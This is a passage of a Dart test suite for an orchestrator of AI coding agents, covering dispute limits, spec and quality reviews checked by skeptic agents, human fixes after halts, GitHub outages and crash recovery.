        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
      ).run();
      expect(gates.calls, contains('t $testFile'));
    });

    test(
      'a file the step does not own is replaced by its test files',
      () async {
        final gates = FakeGates();
        var disputed = false;
        final runner = FakeRunner((spec) {
          if (spec.role == 'implementer' && !disputed) {
            disputed = true;
            return dispute(spec, file: 'packages/demo/test/other_test.dart');
          }
          if (spec.role == 'arbiter') return ruling(spec);
          return defaultAgent(f, spec);
        });
        await chainRun(
          f,
          paths,
          runner: runner,
          gates: gates,
          gh: FakeGitHub(),
        ).run();
        expect(gates.calls.where((c) => c.startsWith('t ')), ['t $testFile']);
      },
    );

    test('a second dispute in a step continues, a third halts', () async {
      final runner = FakeRunner(
        (spec) => switch (spec.role) {
          'implementer' => dispute(spec),
          'arbiter' => ruling(spec),
          _ => defaultAgent(f, spec),
        },
      );
      final log = <String>[];
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
        log: log,
      ).run();
      expect(code, 1);
      expect(runner.calls.where((c) => c.role == 'arbiter'), hasLength(2));
      expect(log.join('\n'), contains('test dispute'));
      final disputes =
          jsonDecode(File(paths.disputes).readAsStringSync()) as Map;
      expect((disputes['01'] as Map)['01-01'], hasLength(2));
    });

    test('disputes_per_step: 1 halts on the second dispute', () async {
      final runner = FakeRunner(
        (spec) => switch (spec.role) {
          'implementer' => dispute(spec),
          'arbiter' => ruling(spec),
          _ => defaultAgent(f, spec),
        },
      );
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
        budgets: const Budgets(disputesPerStep: 1),
      ).run();
      expect(code, 1);
      expect(runner.calls.where((c) => c.role == 'arbiter'), hasLength(1));
    });
  });

  group('the spec review', () {
    test('runs once per step with its diff inlined, skipping characterize '
        'steps', () async {
      f.write(
        'docs/specs/topic/chains/01-first/01-02-b.md',
        stepFile(id: '01-02', tdd: 'characterize', stubs: ''),
      );
      await f.git(['commit', '-qam', 'characterize 01-02']);
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      expect(
        await chainRun(
          f,
          paths,
          runner: runner,
          gates: FakeGates(),
          gh: FakeGitHub(),
        ).run(),
        0,
      );
      final reviews = runner.calls.where((s) => s.role == 'spec-reviewer');
      expect(reviews.map((s) => s.env['AGENT_KEY']), ['review/spec/01-01']);
      final brief = reviews.single.prompt;
      expect(brief, contains('title: Step 01-01'));
      expect(brief, contains('+// 01-01/green'));
      expect(brief, isNot(contains('title: Step 01-02')));
    });

    test('resumes at the step whose review halted', () async {
      var failed = false;
      final runner = FakeRunner((spec) {
        if (spec.env['AGENT_KEY'] == 'review/spec/01-02' && !failed) {
          failed = true;
          return AgentOutcome(
            sessionId: spec.sessionId,
            subtype: 'error_max_turns',
            usage: const Usage(input: 1, output: 1),
            costUsd: 0,
            turns: 1,
          );
        }
        if (spec.env['AGENT_KEY'] == 'review/spec/01-01') {
          return result(spec, {
            'findings': [
              {
                'title': 'off by one',
                'file': 'packages/demo/lib/demo.dart',
                'line': 1,
                'category': 'convention',
                'package': 'packages/demo',
                'body': 'b',
                'spec_ref': '',
              },
            ],
          });
        }
        if (spec.role == 'skeptic') {
          return verdicts(spec, refuteAll: true);
        }
        return defaultAgent(f, spec);
      });
      ChainRun run({bool retry = false}) => chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
        retry: retry,
      );
      expect(await run().run(), 1);
      // The halt was a flake no file records: nothing changed, so RETRY.
      runner.calls.clear();
      expect(await run(retry: true).run(), 0);
      expect(
        [
          for (final s in runner.calls)
            if (s.role == 'spec-reviewer' || s.role == 'skeptic')
              s.env['AGENT_KEY'],
        ],
        ['review/spec/01-02', 'review/spec/01-01-skeptic'],
      );
    });
  });

  test('the quality review has the chain diff inlined', () async {
    final runner = FakeRunner((spec) => defaultAgent(f, spec));
    expect(
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
      ).run(),
      0,
    );
    final brief = runner.calls
        .singleWhere((s) => s.role == 'quality-reviewer')
        .prompt;
    expect(brief, contains('+// 01-01/green'));
    expect(brief, contains('+// 01-02/green'));
  });

  test(
    'confirmed review findings are posted and fixed by one fixer run',
    () async {
      var reviewed = false;
      final runner = FakeRunner((spec) {
        if (spec.role == 'spec-reviewer' && !reviewed) {
          reviewed = true;
          return result(spec, {
            'findings': [
              {
                'title': 'off by one',
                'file': 'packages/demo/lib/demo.dart',
                'line': 1,
                'category': 'correctness',
                'package': 'packages/demo',
                'body': 'b',
                'spec_ref': 'A1',
              },
              {
                'title': 'imagined',
                'file': 'packages/demo/lib/demo.dart',
                'line': 1,
                'category': 'correctness',
                'package': 'packages/demo',
                'body': 'b',
                'spec_ref': '',
              },
            ],
          });
        }
        if (spec.role == 'skeptic') {
          return verdicts(spec, refute: {'S2'});
        }
        return defaultAgent(f, spec);
      });
      final gh = FakeGitHub();
      final gates = FakeGates();
      expect(
        await chainRun(f, paths, runner: runner, gates: gates, gh: gh).run(),
        0,
      );
      final commits = await chainCommits(f);
      final review = [
        for (final c in commits)
          if (c.review == 'spec') '${c.phase} ${c.finding ?? ''}'.trim(),
      ];
      expect(review, ['review-fix S1', 'review']);
      expect(gh.events, contains('review 1'));
      expect(gates.calls, contains(startsWith('quick topic --since=')));
    },
  );

  test('a correctness finding in a test file asks for no new test', () async {
    var reviewed = false;
    final runner = FakeRunner((spec) {
      if (spec.role == 'spec-reviewer' && !reviewed) {
        reviewed = true;
        return result(spec, {
          'findings': [
            {
              'title': 'vacuous property',
              'file': 'packages/demo/test/demo_test.dart',
              'line': 1,
              'category': 'spec',
              'package': 'packages/demo',
              'body': 'b',
              'spec_ref': 'A1',
            },
          ],
        });
      }
      if (spec.role == 'skeptic') {
        return verdicts(spec);
      }
      return defaultAgent(f, spec);
    });
    final gates = FakeGates();
    expect(
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
      ).run(),
      0,
    );
    expect(
      gates.calls.where((c) => c.startsWith('quick ')),
      everyElement(isNot(contains('--require-new-test'))),
    );
    final fix = runner.calls.singleWhere(
      (s) => s.env['AGENT_KEY'] == 'review/spec/S1-fix',
    );
    expect(fix.role, 'fixer');
    final review = [
      for (final c in await chainCommits(f))
        if (c.review == 'spec') '${c.phase} ${c.finding ?? ''}'.trim(),
    ];
    expect(review, ['review-fix S1', 'review']);
  });

  test('a human commit on a halted review finding resolves it', () async {
    // A fixer that writes a protected path is a halt no deferral covers.
    var misbehave = true;
    final runner = FakeRunner((spec) {
      if (spec.role == 'spec-reviewer') {
        return result(spec, {
          'findings': [
            {
              'title': 'weak test',
              'file': 'packages/demo/lib/demo.dart',
              'line': 1,
              'category': 'correctness',
              'package': 'packages/demo',
              'body': 'b',
              'spec_ref': 'A1',
            },
          ],
        });
      }
      if (spec.role == 'skeptic') {
        return verdicts(spec);
      }
      if (spec.role == 'fixer' && misbehave) {
        f.write('docs/oops.md', 'x\n');
      }
      return defaultAgent(f, spec);
    });
    final gates = FakeGates();
    expect(
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
      ).run(),
      1,
    );
    misbehave = false;
    f.delete('docs/oops.md');
    f.write('packages/demo/test/demo_test.dart', 'void main() {}\n');
    await f.git(['add', '-A']);
    await f.git([
      'commit',
      '-q',
      '-m',
      'fix by hand\n\nAgent-Topic: topic\nAgent-Chain: 01\n'
          'Agent-Step: review/spec/S1\nAgent-Phase: human',
    ]);
    runner.calls.clear();
    gates.calls.clear();
    expect(
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
      ).run(),
      0,
    );
    expect(
      runner.calls.where(
        (s) => '${s.env['AGENT_KEY']}'.startsWith('review/spec/S1'),
      ),
      isEmpty,
      reason: 'the operator resolved S1, so no fix agent ran',
    );
    expect(
      gates.calls,
      contains(startsWith('chain-gate topic 01')),
      reason: 'the post-review chain gate still verifies the hand fix',
    );
  });

  test(
    'uncommitted changes without an interrupted phase stop preflight',
    () async {
      f.write('packages/demo/lib/demo.dart', 'int answer() => 7;\n');
      await expectLater(
        chainRun(
          f,
          paths,
          runner: FakeRunner((spec) => defaultAgent(f, spec)),
          gates: FakeGates(),
          gh: FakeGitHub(),
        ).run(),
        throwsA(predicate((e) => '$e'.contains('uncommitted changes'))),
      );
    },
  );

  test('a human fix after a halt re-runs that phase gate first', () async {
    final gates = FakeGates()
      ..script['green'] = List.filled(10, false, growable: true);
    final runner = FakeRunner((spec) => defaultAgent(f, spec));
    expect(
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
      ).run(),
      1,
    );
    await f.git(['add', '-A']);
    await f.git([
      'commit',
      '-q',
      '-m',
      'fix by hand\n\nAgent-Topic: topic\nAgent-Chain: 01\nAgent-Step: 01-01\nAgent-Phase: human',
    ]);
    runner.calls.clear();
    expect(
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
      ).run(),
      0,
    );
    expect(
      runner.calls.where((s) => s.env['AGENT_KEY'] == '01-01/green'),
      isEmpty,
      reason: 'the gate passed after the human fix, so no implementer ran',
    );
  });

  group('infrastructure failures', () {
    List<Map<String, Object?>> halts() => [
      for (final r in Ledger(paths.ledger('01')).read())
        if (r['kind'] == 'halt') r,
    ];

    FakeRunner agents() => FakeRunner((spec) => defaultAgent(f, spec));

    InfraFailure outage(String what) =>
        InfraFailure(what, GateError('HTTP 502', transient: true));

    File? crashLog() =>
        Directory(paths.dir)
            .listSync()
            .whereType<File>()
            .where((e) => p.basename(e.path).startsWith('crash-'))
            .firstOrNull;

    test(
      'display writes that fail never stop the run; the next sync fixes them',
      () async {
        final gh = FakeGitHub()..failures['editPr'] = 1000;
        final run = chainRun(
          f,
          paths,
          runner: agents(),
          gates: FakeGates(),
          gh: gh,
        );
        expect(await run.run(), 0);
        expect(File(paths.needsSync).existsSync(), isTrue);
        expect(
          gh.prs['feat-topic--01']!.body,
          isNot(contains('ready for review')),
        );

        gh.failures.clear();
        await run.syncGitHub('ready for review');
        expect(gh.prs['feat-topic--01']!.body, contains('ready for review'));
        expect(File(paths.needsSync).existsSync(), isFalse);
      },
    );

    test('three failed editPr calls leave the final body right', () async {
      final gh = FakeGitHub()..failures['editPr'] = 3;
      expect(
        await chainRun(
          f,
          paths,
          runner: agents(),
          gates: FakeGates(),
          gh: gh,
        ).run(),
        0,
      );
      expect(gh.prs['feat-topic--01']!.body, contains('ready for review'));
      expect(File(paths.needsSync).existsSync(), isFalse);
    });

    test(
      'the next run starts with a sync when the last one left work undone',
      () async {
        File(paths.needsSync)
          ..parent.createSync(recursive: true)
          ..writeAsStringSync('');
        final gh = FakeGitHub();
        await chainRun(
          f,
          paths,
          runner: agents(),
          gates: FakeGates(),
          gh: gh,
        ).run();
        expect(File(paths.needsSync).existsSync(), isFalse);
        expect(gh.displayed, isNotEmpty);
      },
    );

    test('only display writes run with the short budget', () async {
      final gh = FakeGitHub();
      await chainRun(
        f,
        paths,
        runner: agents(),
        gates: FakeGates(),
        gh: gh,
      ).run();
      expect(gh.displayed, contains('editPr'));
      expect(
        gh.displayed,
        isNot(
          anyOf(
            contains('review'),
            contains('markReady'),
            contains('createPr'),
          ),
        ),
        reason: 'critical writes keep the full 30 minutes',
      );
    });

    test(
      'GitHub unreachable while posting the review halts as infrastructure',
      () async {
        final gh = FakeGitHub()
          ..failures['review'] = 1000
          ..failure = outage('gh api reviews');
        final code = await chainRun(
          f,
          paths,
          runner: agents(),
          gates: FakeGates(),
          gh: gh,
        ).run();
        expect(code, 3);
        expect(halts().single, containsPair('infra', true));
        expect(halts().single['reason'], 'GitHub unreachable');
        expect(gh.events, contains('labels [agent:halted]'));
        expect(gh.posted.join('\n'), contains('unchanged'));
        expect(
          (await chainCommits(f)).map((c) => c.phase),
          isNot(contains('review')),
        );
      },
    );

    test('a re-run after the outage finishes the chain unchanged', () async {
      final down = FakeGitHub()
        ..failures['review'] = 1000
        ..failure = outage('gh api reviews');
      expect(
        await chainRun(
          f,
          paths,
          runner: agents(),
          gates: FakeGates(),
          gh: down,
        ).run(),
        3,
      );
      expect(
        await chainRun(
          f,
          paths,
          runner: agents(),
          gates: FakeGates(),
          gh: FakeGitHub(),
        ).run(),
        0,
      );
    });

    test('the preflight PR lookup failing is reported, not thrown', () async {
      final gh = FakeGitHub()
        ..failures['createPr'] = 1000
        ..failure = outage('gh pr create');
      final code = await chainRun(
        f,
        paths,
        runner: agents(),
        gates: FakeGates(),
        gh: gh,
      ).run();
      expect(code, 3);
      expect(halts().single, containsPair('infra', true));
      expect(
        gh.events,
        isNot(contains('labels [agent:halted]')),
        reason: 'no PR yet',
      );
    });

    test('an unexpected exception becomes a halt with a crash log', () async {
      final gates = FakeGates()
        ..onRun = (args) {
          if (args.first == 'red') throw StateError('boom');
        };
      final gh = FakeGitHub();
      final code = await chainRun(
        f,
        paths,
        runner: agents(),
        gates: gates,
        gh: gh,
      ).run();
      expect(code, 3);
      expect(
        halts().single['reason'],
        contains('orchestrator error: StateError'),
      );
      expect(halts().single, containsPair('infra', true));
      final log = crashLog()!.readAsStringSync();
      expect(log, allOf(contains('boom'), contains('StateError')));
      expect(log, contains('#0'), reason: 'the stack trace');
      expect(gh.events, contains('labels [agent:halted]'));
    });

    test(
      'a crash log that cannot be written still reports the crash',
      () async {
        final at = DateTime.utc(2026, 1, 2, 3, 4, 5);
        final stamp = at.toIso8601String().replaceAll(':', '-');
        Directory('${paths.dir}/crash-$stamp.log').createSync(recursive: true);
        final gates = FakeGates()
          ..onRun = (args) {
            if (args.first == 'red') throw StateError('boom');
          };
        final code = await chainRun(
          f,
          paths,
          runner: agents(),
          gates: gates,
          gh: FakeGitHub(),
          now: () => at,
        ).run();
        expect(code, 3);
        expect(
          halts().single['reason'],
          contains('orchestrator error: StateError'),
        );
        expect(halts().single, containsPair('infra', true));
      },
    );

    test(
      'an error for a human mid-run is a halt too, not an infra one',
      () async {
        final gates = FakeGates()
          ..onRun = (args) {
            if (args.first == 'red') throw GateError('git index.lock exists');
          };
        final gh = FakeGitHub();
        final code = await chainRun(
          f,
          paths,
          runner: agents(),
          gates: gates,
          gh: gh,
        ).run();
        expect(code, 1);
        expect(halts().single['reason'], contains('git index.lock exists'));
        expect(halts().single.containsKey('infra'), isFalse);
        expect(gh.events, contains('labels [agent:halted]'));
      },
    );

    test('a GateError before the PR exists still reaches the caller', () async {
      f.write('docs/specs/topic/plan.md', 'not a plan');
      await expectLater(
        chainRun(
          f,
          paths,
          runner: agents(),
          gates: FakeGates(),
          gh: FakeGitHub(),
        ).run(),
        throwsA(isA<GateError>()),
      );
    });

    test('a halt report survives GitHub being down', () async {
      final gh = FakeGitHub()
        ..failures['commentPr'] = 1000
        ..failures['editPr'] = 1000;
      final code = await chainRun(
        f,
        paths,
        runner: agents(),
        gates: FakeGates()..timeouts['red'] = 2,
        gh: gh,
      ).run();
      expect(code, 1);
      expect(halts().single['reason'], contains('timed out twice'));
      expect(File(paths.needsSync).existsSync(), isTrue);
    });

    test('an infrastructure halt keeps the in-progress record', () async {
      paths.ensure();
      InProgress(
        chain: '01',
        key: '01-01/green',
        role: 'implementer',
        rung: 1,
        attempt: 1,
        session: 's',
        model: 'm',
        effort: 'e',
      ).save(paths.inProgress);
      await chainRun(
        f,
        paths,
        runner: agents(),
        gates: FakeGates(),
        gh: FakeGitHub(),
      ).reportHalt(Halt('01-01/green', 'GitHub unreachable', infra: true));
      expect(File(paths.inProgress).existsSync(), isTrue);
    });

    test(
      'a halt that a human must fix still clears the in-progress record',
      () async {
        final gates = FakeGates()..timeouts['red'] = 2;
        await chainRun(
          f,
          paths,
          runner: agents(),
          gates: gates,
          gh: FakeGitHub(),
        ).run();
        expect(File(paths.inProgress).existsSync(), isFalse);
      },
    );

    test(
      'an agent that died before any API call restarts in a new session',
      () async {
        var died = false;
        final runner = FakeRunner((spec) {
          if (spec.role == 'test-writer' && !died) {
            died = true;
            return AgentOutcome(
              sessionId: spec.sessionId,
              isError: true,
              subtype: 'crash',
            );
          }
          return defaultAgent(f, spec);
        });
        final code = await chainRun(
          f,
          paths,
          runner: runner,
          gates: FakeGates(),
          gh: FakeGitHub(),
        ).run();
        expect(code, 0);
        final writers = runner.calls
            .where((s) => s.role == 'test-writer')
            .toList();
        expect(writers[1].sessionId, isNot(writers[0].sessionId));
        expect(writers[1].resume, isFalse);
        expect(writers[1].prompt, writers[0].prompt);
      },
    );

    test('an agent that died after API calls resumes its session', () async {
      var died = false;
      final runner = FakeRunner((spec) {
        if (spec.role == 'test-writer' && !died) {
          died = true;
          return AgentOutcome(
            sessionId: spec.sessionId,
            isError: true,
            subtype: 'crash',
            calls: 3,
          );
        }
        return defaultAgent(f, spec);
      });
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
      ).run();
      final writers = runner.calls
          .where((s) => s.role == 'test-writer')
          .toList();
      expect(writers[1].sessionId, writers[0].sessionId);
      expect(writers[1].resume, isTrue);
    });

    test(
      'the new session of a restarted agent is what a crash resumes',
      () async {
        var died = false;
        final runner = FakeRunner((spec) {
          if (spec.role == 'test-writer' && !died) {
            died = true;
            return AgentOutcome(
              sessionId: spec.sessionId,
              isError: true,
              subtype: 'crash',
            );
          }
          if (spec.role == 'test-writer') {
            throw const ProcessException('claude', [], 'killed');
          }
          return defaultAgent(f, spec);
        });
        await chainRun(
          f,
          paths,
          runner: runner,
          gates: FakeGates(),
          gh: FakeGitHub(),
        ).run();
        final writers = runner.calls
            .where((s) => s.role == 'test-writer')
            .toList();
        expect(
          InProgress.load(paths.inProgress)!.session,
          writers[1].sessionId,
        );
      },
    );

    test('flutter pub get is retried when pub.dev is unreachable', () async {
      // deps seeds the sandbox's native assets from a cache that must exist.
      Directory(p.join(f.dir.path, '.dart_tool/hooks_runner/shared/download-x'))
          .createSync(recursive: true);
      final shell = RecordingShell(passThrough: (e, a) => e == 'git');
      shell.onEach((e, a) => e == 'flutter', [
        const ProcResult(
          1,
          '',
          'Got socket error trying to find package x: Network is unreachable',
        ),
        const ProcResult(0, 'Got dependencies!', ''),
      ]);
      final ws = Workspace(f.dir.path, shell);
      final clock = FunctionClock(DateTime.now, (_) async {});
      final parts = chainParts(ws, paths, clock: clock, log: (_) {});
      final run = ChainRun(
        ws: ws,
        git: gitFor(ws),
        launcher: RunShLauncher(ws.shell, paths),
        repo: parts.repo,
        ledger: parts.ledger,
        infra: parts.infra,
        topic: 'topic',
        chainNumber: 1,
        paths: paths,
        github: FakeGitHub(),
        runner: agents(),
        gates: FakeGates(),
        sdk: '/sdk',
        log: (_) {},
        clock: clock,
        checkSdk: () async => [],
        historyPath: p.join(paths.dir, 'history.jsonl'),
      );
      await run.resolveDependencies();
      expect(shell.calls.where((c) => c.$1 == 'flutter'), hasLength(2));
    });
  });

  group('one skeptic per reviewer run', () {
    /// Reviewers return as many findings as [found] gives for their key
    /// (`review/spec/01-01`, `review/quality/B1`); skeptics answer [skeptic],
    /// by default refuting everything.
    FakeRunner runnerOf(
      Map<String, int> found, {
      AgentOutcome Function(AgentSpec spec)? skeptic,
      void Function(AgentSpec spec)? afterWork,
    }) => FakeRunner((spec) {
      if (spec.role == 'spec-reviewer' || spec.role == 'quality-reviewer') {
        final n = found[spec.env['AGENT_KEY']] ?? 0;
        return result(spec, {
          'findings': [for (var i = 0; i < n; i++) finding('finding $i')],
        });
      }
      if (spec.role == 'skeptic') {
        return (skeptic ?? (s) => verdicts(s, refuteAll: true))(spec);
      }
      final done = defaultAgent(f, spec);
      afterWork?.call(spec);
      return done;
    });

    Future<int> run(
      FakeRunner runner, {
      Budgets budgets = const Budgets(),
      bool retry = false,
    }) => chainRun(
      f,
      paths,
      runner: runner,
      gates: FakeGates(),
      gh: FakeGitHub(),
      budgets: budgets,
      retry: retry,
    ).run();

    List<AgentSpec> skeptics(FakeRunner r) => [
      for (final s in r.calls)
        if (s.role == 'skeptic') s,
    ];

    List<Map<String, Object?>> verdictRecords() =>
        Ledger(paths.ledger('01'))
            .read()
            .where((r) => r['kind'] == 'verdict')
            .toList();

    test('a spec review of two steps, 3 findings and 0, launches one skeptic '
        "that gets all three ids and that step's diff", () async {
      final r = runnerOf({'review/spec/01-01': 3});
      expect(await run(r), 0);
      final launched = skeptics(r);
      expect(launched, hasLength(1));
      expect(launched.single.env['AGENT_KEY'], 'review/spec/01-01-skeptic');
      final brief = launched.single.prompt;
      expect(findingIds(launched.single), ['S1', 'S2', 'S3']);
      expect(brief, contains('+// 01-01/green'));
      expect(brief, isNot(contains('01-02/green')));
    });

    test('records one verdict per finding in the ledger', () async {
      final r = runnerOf({
        'review/spec/01-01': 3,
      }, skeptic: (s) => verdicts(s, refute: {'S2'}));
      expect(await run(r), 0);
      expect(
        [
          for (final v in verdictRecords())
            '${v['stage']} ${v['id']} ${v['refuted']} ${v['source']}',
        ],
        ['spec S1 false 01-01', 'spec S2 true 01-01', 'spec S3 false 01-01'],
      );
    });

    test('findings of two reviewer runs are never mixed: 2 launches for 6 '
        'findings', () async {
      final r = runnerOf({'review/spec/01-01': 3, 'review/spec/01-02': 3});
      expect(await run(r), 0);
      final launched = skeptics(r);
      expect(
        [for (final s in launched) findingIds(s)],
        [
          ['S1', 'S2', 'S3'],
          ['S4', 'S5', 'S6'],
        ],
      );
      expect(launched.last.prompt, contains('+// 01-02/green'));
    });

    test(
      'a quality review of two batches launches a skeptic per batch',
      () async {
        // Two files of about 30k characters do not fit one 40k batch.
        final padding = '${List.filled(500, '// ${'x' * 56}').join('\n')}\n';
        final r = runnerOf(
          {'review/quality/B1': 2, 'review/quality/B2': 2},
          afterWork: (spec) {
            if (spec.env['AGENT_STEP'] != '01-01') return;
            if (spec.role == 'test-writer' || spec.role == 'implementer') {
              final file = spec.role == 'test-writer'
                  ? 'packages/demo/test/answer_01_01_test.dart'
                  : 'packages/demo/lib/demo.dart';
              f.write(file, '${f.ws.read(file)}$padding');
            }
          },
        );
        expect(await run(r), 0);
        expect([
          for (final s in r.calls)
            if (s.role == 'quality-reviewer') s,
        ], hasLength(2));
        final launched = skeptics(r);
        expect(
          [for (final s in launched) s.env['AGENT_KEY']],
          ['review/quality/B1-skeptic', 'review/quality/B2-skeptic'],
        );
        expect(findingIds(launched[0]), ['Q1', 'Q2']);
        expect(findingIds(launched[1]), ['Q3', 'Q4']);
        expect(launched[0].prompt, contains('packages/demo/lib/demo.dart'));
        expect(launched[0].prompt, isNot(contains('answer_01_01_test.dart')));
        expect(launched[1].prompt, contains('answer_01_01_test.dart'));
      },
    );

    test('a finding without a verdict gets one more skeptic', () async {
      var first = true;
      final r = runnerOf(
        {'review/spec/01-01': 3},
        skeptic: (s) {
          final omit = first ? {'S3'} : <String>{};
          first = false;
          return verdicts(s, refuteAll: true, omit: omit);
        },
      );
      expect(await run(r), 0);
      final launched = skeptics(r);
      expect(launched, hasLength(2));
      expect(findingIds(launched[1]), ['S3']);
      expect(
        [for (final v in verdictRecords()) '${v['id']} ${v['refuted']}'],
        ['S1 true', 'S2 true', 'S3 true'],
      );
    });

    test(
      'a finding still without a verdict is confirmed, not dropped',
      () async {
        final r = runnerOf({
          'review/spec/01-01': 3,
        }, skeptic: (s) => verdicts(s, refuteAll: true, omit: {'S3'}));
        expect(await run(r), 0);
        expect(skeptics(r), hasLength(2));
        final commits = await chainCommits(f);
        expect([
          for (final c in commits)
            if (c.review == 'spec') '${c.phase} ${c.finding ?? ''}'.trim(),
        ], contains('review-fix S3'));
        expect(
          [for (final v in verdictRecords()) '${v['id']} ${v['refuted']}'],
          ['S1 true', 'S2 true', 'S3 false'],
        );
      },
    );

    test('a verdict for an id outside the group is ignored', () async {
      final r = runnerOf(
        {'review/spec/01-01': 1},
        skeptic: (s) => result(s, {
          'verdicts': [
            {'id': 'S9', 'refuted': true, 'reasoning': 'r'},
            {'id': 'S1', 'refuted': true, 'reasoning': 'r'},
          ],
        }),
      );
      expect(await run(r), 0);
      expect(skeptics(r), hasLength(1));
      expect(verdictRecords().map((v) => v['id']), ['S1']);
    });

    test('a group over skeptic_batch is split in order', () async {
      final r = runnerOf({'review/spec/01-01': 10});
      expect(await run(r, budgets: const Budgets(skepticBatch: 8)), 0);
      final launched = skeptics(r);
      expect(launched, hasLength(2));
      expect(findingIds(launched[0]), [for (var i = 1; i <= 8; i++) 'S$i']);
      expect(findingIds(launched[1]), ['S9', 'S10']);
      expect(launched[0].env['AGENT_KEY'], isNot(launched[1].env['AGENT_KEY']));
    });

    test(
      'a halt between groups resumes at the next unchallenged group',
      () async {
        var launches = 0;
        final r = runnerOf(
          {'review/spec/01-01': 2, 'review/spec/01-02': 1},
          skeptic: (s) => ++launches == 1
              ? verdicts(s, refuteAll: true)
              : AgentOutcome(
                  sessionId: s.sessionId,
                  subtype: 'error_max_turns',
                  usage: const Usage(input: 1, output: 1),
                ),
        );
        expect(await run(r), 1);
        expect(skeptics(r), hasLength(2));
        r.calls.clear();
        // The halt was a flake no file records: nothing changed, so RETRY.
        final again = runnerOf({
          'review/spec/01-01': 2,
          'review/spec/01-02': 1,
        });
        expect(await run(again, retry: true), 0);
        expect(
          [
            for (final s in again.calls)
              if (s.role != 'scribe' &&
                  s.env['AGENT_KEY']!.startsWith('review/'))
                s.env['AGENT_KEY'],
          ],
          ['review/spec/01-02-skeptic', 'review/quality/B1'],
        );
      },
    );

    test('an old state file with no source is challenged one finding per '
        'launch', () async {
      var launches = 0;
      final r = runnerOf(
        {'review/spec/01-01': 2},
        skeptic: (s) => ++launches == 1
            ? AgentOutcome(
                sessionId: s.sessionId,
                subtype: 'error_max_turns',
                usage: const Usage(input: 1, output: 1),
              )
            : verdicts(s, refuteAll: true),
      );
      expect(await run(r), 1);
      final file = File(paths.review('01', 'spec'));
      final old = jsonDecode(file.readAsStringSync()) as Map<String, Object?>;
      for (final f in (old['findings']! as List).cast<Map<String, Object?>>()) {
        f.remove('source');
      }
      file.writeAsStringSync(jsonEncode(old));
      r.calls.clear();
      expect(await run(r, retry: true), 0);
      final launched = skeptics(r);
      expect(
        [for (final s in launched) s.env['AGENT_KEY']],
        ['review/spec/S1-skeptic', 'review/spec/S2-skeptic'],
      );
      expect(
        [for (final s in launched) findingIds(s)],
        [
          ['S1'],
          ['S2'],
        ],
      );
    });
  });

  group('review remediation', () {
    const secret = 'phc_FAKE0000apikey00000';

    Map<String, Object?> found(
      String title, {
      String category = 'convention',
      String file = 'packages/demo/lib/demo.dart',
      List<String>? removeTests,
    }) => {
      'title': title,
      'file': file,
      'line': 1,
      'category': category,
      'package': 'packages/demo',
      'body': 'b',
      'spec_ref': '',
      'remove_tests': ?removeTests,
    };

    /// The first spec review returns [findings]; the skeptic confirms every
    /// one; [other] plays the writers before [defaultAgent] does.
    FakeRunner runnerWith(
      List<Map<String, Object?>> findings, {
      AgentOutcome? Function(AgentSpec spec)? other,
    }) => FakeRunner((spec) {
      if (spec.role == 'spec-reviewer') {
        return result(spec, {
          'findings': spec.env['AGENT_KEY'] == 'review/spec/01-01'
              ? findings
              : <Object>[],
        });
      }
      if (spec.role == 'skeptic') return verdicts(spec);
      return other?.call(spec) ?? defaultAgent(f, spec);
    });

    Future<int> run(
      FakeRunner runner,
      FakeGates gates,
      FakeGitHub gh, {
      bool retry = false,
      List<String>? log,
    }) => chainRun(
      f,
      paths,
      runner: runner,
      gates: gates,
      gh: gh,
      retry: retry,
      log: log,
    ).run();

    List<AgentSpec> launches(FakeRunner r, String key) => [
      for (final s in r.calls)
        if (s.env['AGENT_KEY'] == key) s,
    ];

    Future<List<String>> specReview() async => [
      for (final c in await chainCommits(f))
        if (c.review == 'spec') '${c.phase} ${c.finding ?? ''}'.trim(),
    ];

    test('a correctness finding in lib/ goes to one fixer that must add a '
        'test', () async {
      final runner = runnerWith([found('off by one', category: 'correctness')]);
      final gates = FakeGates();
      expect(await run(runner, gates, FakeGitHub()), 0);
      final fix = launches(runner, 'review/spec/S1-fix');
      expect(fix.map((s) => s.role), ['fixer']);
      expect(
        runner.calls.where(
          (s) =>
              '${s.env['AGENT_KEY']}'.startsWith('review/') &&
              (s.role == 'test-writer' || s.role == 'implementer'),
        ),
        isEmpty,
      );
      expect(
        gates.calls,
        contains(
          matches(
            r'^quick topic --since=[0-9a-f]+ '
            r'--require-new-test=packages/demo$',
          ),
        ),
      );
      expect(
        fix.single.prompt,
        contains(
          'Add or strengthen a test that fails without your fix and passes '
          'with it',
        ),
      );
      expect(await specReview(), ['review-fix S1', 'review']);
    });

    test('a convention finding is not asked for a new test', () async {
      final gates = FakeGates();
      expect(await run(runnerWith([found('naming')]), gates, FakeGitHub()), 0);
      final quick = gates.calls.where((c) => c.startsWith('quick '));
      expect(quick, isNotEmpty);
      expect(quick, everyElement(isNot(contains('--require-new-test'))));
    });

    test('a finding with remove_tests passes the names to the gate in a '
        'file the sandboxed gate can read', () async {
      const names = ['old case', 'packages/demo/test/old_test.dart'];
      final runner = runnerWith([
        found(
          'stale test',
          category: 'tests',
          file: 'packages/demo/test/old_test.dart',
          removeTests: names,
        ),
      ]);
      String? flag;
      Object? contents;
      final gates = FakeGates()
        ..onRun = (args) {
          if (args.first != 'quick') return;
          for (final a in args) {
            if (!a.startsWith('--allow-removed=')) continue;
            flag = a.substring('--allow-removed='.length);
            contents = jsonDecode(File(flag!).readAsStringSync());
          }
        };
      expect(await run(runner, gates, FakeGitHub()), 0);
      expect(flag, isNotNull, reason: 'the gate got --allow-removed');
      expect(contents, names);
      expect(
        p.isWithin(paths.binDir, flag!),
        isTrue,
        reason: 'in the state dir, where the gate sandbox mounts it read-only',
      );
